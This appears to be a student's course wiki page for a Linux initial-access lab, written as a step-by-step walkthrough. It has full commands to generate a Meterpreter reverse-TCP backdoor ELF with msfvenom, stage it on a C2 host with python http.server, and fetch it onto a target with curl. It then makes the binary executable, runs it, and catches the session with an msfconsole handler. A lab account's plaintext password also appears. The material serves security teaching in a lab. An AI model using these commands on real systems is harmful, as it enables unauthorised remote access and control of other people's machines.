## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-10-%E2%80%90-Linux-Initial-Access)

# The same idea on Linux
You already built a backdoor application against Windows. Linux works the same way. The payload generator is still msfvenom, and the command changes in one place: the format flag is -f elf instead of -f exe. ELF is the native executable format on Linux, the way PE is on Windows.

1. Run the command below to generate a rat: 
```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=12443 -f elf -o backdoor
```
<img width="800" height="169" alt="image" src="https://github.com/user-attachments/assets/5f9a98aa-5a64-47de-aedb-3356e8763279" />

***
 
<img width="316" height="112" alt="image" src="https://github.com/user-attachments/assets/2a7a1669-5737-405a-ab9d-c98b0f1dff7e" />

***

2. Start a listener on your server (Make sure you are in the same directory as your rat): 
```
cd ~/Downloads
python3 -m http.server 8000
```
<img width="510" height="92" alt="image" src="https://github.com/user-attachments/assets/33008b45-3db9-41f6-b996-e46d6ebcdf31" />

***

3. ssh into your bthomas user account (passwd: ChamplainPickles1): 
```
ssh bthomas@192.168.77.50
```
<img width="894" height="217" alt="image" src="https://github.com/user-attachments/assets/936bacb0-a4df-405b-a3c6-b1964e390279" />

4. curl your rat from your kali machine to bthomas
```
curl http://192.168.77.60:8000/backdoor -o backdoor
```
<img width="678" height="214" alt="image" src="https://github.com/user-attachments/assets/f4b1a00f-aa38-44a4-8e6b-ff8aca8aeb2f" />

***
5. Start a msfconsole session: 
```
msfconsole -q
   use exploit/multi/handler
   set PAYLOAD linux/x64/meterpreter/reverse_tcp
   set LHOST 192.168.77.60
   set LPORT 12443
   exploit -j
```
<img width="635" height="364" alt="image" src="https://github.com/user-attachments/assets/148b5f6b-a713-4ab5-a173-e15afb3f4976" />

6. Run the executable on bthomas VM: 
```
chmod +x backdoor && ./backdoor
```
<img width="402" height="69" alt="image" src="https://github.com/user-attachments/assets/fba51a91-1f43-4ade-8f1a-9cd86e95ab8e" />

***
<img width="672" height="100" alt="image" src="https://github.com/user-attachments/assets/b75564a2-4c38-497a-b0f5-4daabdc99c65" />


The rest of the flow is unchanged. Generate the payload. Stage it on your C2 host (you have done python http.server staging before, and that part is exactly the same). Execute the binary on your Linux target. Catch the Meterpreter session in your handler.

# Build and Run it
<img width="793" height="246" alt="image" src="https://github.com/user-attachments/assets/45116413-47ea-43c2-bb0c-728ad6455a85" />

Stay inside the Lesson 1 ground rules while you work. One small binary, one execution, one session.

## Which commands cross over
Linux Meterpreter and Windows Meterpreter share a name and not much else. Some commands behave identically, some produce different output, and some do not exist. Finding out which commands cross over is the point of this task. Take the six Meterpreter enumeration commands you used on Windows, run each one against your Linux session, and record what happens.

| Meterpreter Command | Worked on Linux | Notes |
| - | - | - | 
| `getiud` | YES | <img width="225" height="66" alt="image" src="https://github.com/user-attachments/assets/79839e6c-1f07-4f57-b14e-a203fccdd435" /> | 
| `sysinfo` | YES | <img width="433" height="121" alt="image" src="https://github.com/user-attachments/assets/11190c9f-e696-4775-a27e-fcb5070d36d7" /> | 
| `ipconfig` | YES | <img width="392" height="209" alt="image" src="https://github.com/user-attachments/assets/b5d25e57-a6b4-499a-a909-68ab172855f9" /> | 
| `ps` | YES | <img width="503" height="216" alt="image" src="https://github.com/user-attachments/assets/c3f4e425-cc85-4556-b4e0-98d5395d8166" /> | 

<img width="792" height="196" alt="image" src="https://github.com/user-attachments/assets/9d26c87e-4d98-486c-9bf3-aaef1ab549c0" />









